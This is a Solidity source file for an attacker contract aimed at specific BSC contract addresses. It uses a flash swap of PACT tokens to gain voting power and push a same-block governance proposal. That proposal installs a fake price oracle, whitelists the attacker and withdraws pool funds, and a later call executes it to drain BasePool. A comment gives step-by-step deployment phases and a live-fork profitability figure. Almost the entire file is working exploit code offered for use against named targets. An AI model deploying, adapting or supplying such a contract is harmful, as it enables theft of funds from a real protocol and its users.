// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address,uint256) external returns (bool);
    function delegate(address) external;
    function getPriorVotes(address,uint256) external view returns (uint256);
}
interface IWBNB is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IPair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112,uint112,uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}
interface IBasePool {
    function isWhitelisted(address) external view returns (bool);
    function changeEthToToken() external payable;
}
interface IGovernor {
    function createDefaultPropose(address[] calldata targets, uint256[] calldata values, string[] calldata signatures, bytes[] calldata calldatas, string calldata description) external returns (uint256);
    function execute(uint256 proposalId) external payable;
    function state(uint256 proposalId) external view returns (uint8);
}

contract MaliciousOracle {
    function update() external {}
    function consultAB(uint256) external pure returns (uint256) { return 1e36; }
    function consultBA(uint256) external pure returns (uint256) { return 1; }
}

/// @notice EX-13 BSC residual-cycle attacker (GovernorPACT same-block flash-vote -> BasePool drain).
/// Deploy, fund with 0.03 BNB + gas, run phases: buyPact -> (>=1 block) prepareAttack -> wait 64,800 blocks -> executeAndDrain -> sellAllPact.
/// NO-GO at current state: live fork measured net ~+$0.20 after gas (one-shot), below $5 threshold.
contract Attacker {
    IERC20 public constant PACT = IERC20(0x66e7CE35578A37209d01F99F3d2fF271f981F581);
    IWBNB public constant WBNB = IWBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IPair public constant PAIR = IPair(0x645C3f33b357b5E67D546a10715C90C562556090);
    IGovernor public constant GOV = IGovernor(0x13c674c7F56232592c19e5fBBa345b8D3A9DC99f);
    IBasePool public constant BASEPOOL = IBasePool(0x8704F0CF62F86426fc6a640DaAeCc065a609a5Fa);

    MaliciousOracle public oracle;
    uint256 public proposalId;
    uint256 public flashAmount;
    bool public attacked;

    receive() external payable {}

    function buyPact(uint256 wbnbIn) external payable {
        require(wbnbIn > 0 && msg.value == wbnbIn, "send BNB value equal to wbnbIn");
        WBNB.deposit{value: msg.value}();
        PACT.delegate(address(this));
        WBNB.transfer(address(PAIR), wbnbIn);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        uint256 amountOut = (wbnbIn * 997 * uint256(r0)) / (uint256(r1) * 1000 + wbnbIn * 997);
        PAIR.swap(amountOut, 0, address(this), "");
    }

    function prepareAttack(uint256 borrowPact) external {
        require(PACT.getPriorVotes(address(this), block.number - 1) > 2489567849999999999994715, "threshold not held at N-1");
        flashAmount = borrowPact;
        oracle = new MaliciousOracle();
        PAIR.swap(borrowPact, 0, address(this), "attack");
    }

    function uniswapV2Call(address, uint, uint, bytes calldata) external {
        require(msg.sender == address(PAIR), "pair only");
        require(!attacked, "once");
        attacked = true;
        address[] memory targets = new address[](4);
        uint256[] memory values = new uint256[](4);
        string[] memory sigs = new string[](4);
        bytes[] memory datas = new bytes[](4);
        targets[0] = address(BASEPOOL);
        sigs[0] = "changeOracleAddress(address)";
        datas[0] = abi.encode(address(oracle));
        targets[1] = address(BASEPOOL);
        sigs[1] = "whitelistAdd(address)";
        datas[1] = abi.encode(address(this));
        targets[2] = address(BASEPOOL);
        sigs[2] = "buylimitsUpdate(uint256)";
        datas[2] = abi.encode(uint256(0));
        targets[3] = address(BASEPOOL);
        sigs[3] = "withdrawEthForExpiredTransaction(address)";
        datas[3] = abi.encode(address(this));
        proposalId = GOV.createDefaultPropose(targets, values, sigs, datas, "governance takeover");
        uint256 owed = (flashAmount * 1000) / 997 + 1;
        require(PACT.balanceOf(address(this)) >= owed, "insufficient to repay");
        PACT.transfer(address(PAIR), owed);
    }

    function executeAndDrain() external {
        require(GOV.state(proposalId) == 3, "proposal not Succeeded");
        GOV.execute(proposalId);
        require(BASEPOOL.isWhitelisted(address(this)), "not whitelisted");
        BASEPOOL.changeEthToToken{value: 1}();
    }

    function sellAllPact() external {
        uint256 bal = PACT.balanceOf(address(this));
        PACT.transfer(address(PAIR), bal);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        uint256 amountOut = (bal * 997 * uint256(r1)) / (uint256(r0) * 1000 + bal * 997);
        PAIR.swap(0, amountOut, address(this), "");
        uint256 wbal = WBNB.balanceOf(address(this));
        if (wbal > 0) WBNB.withdraw(wbal);
    }
}
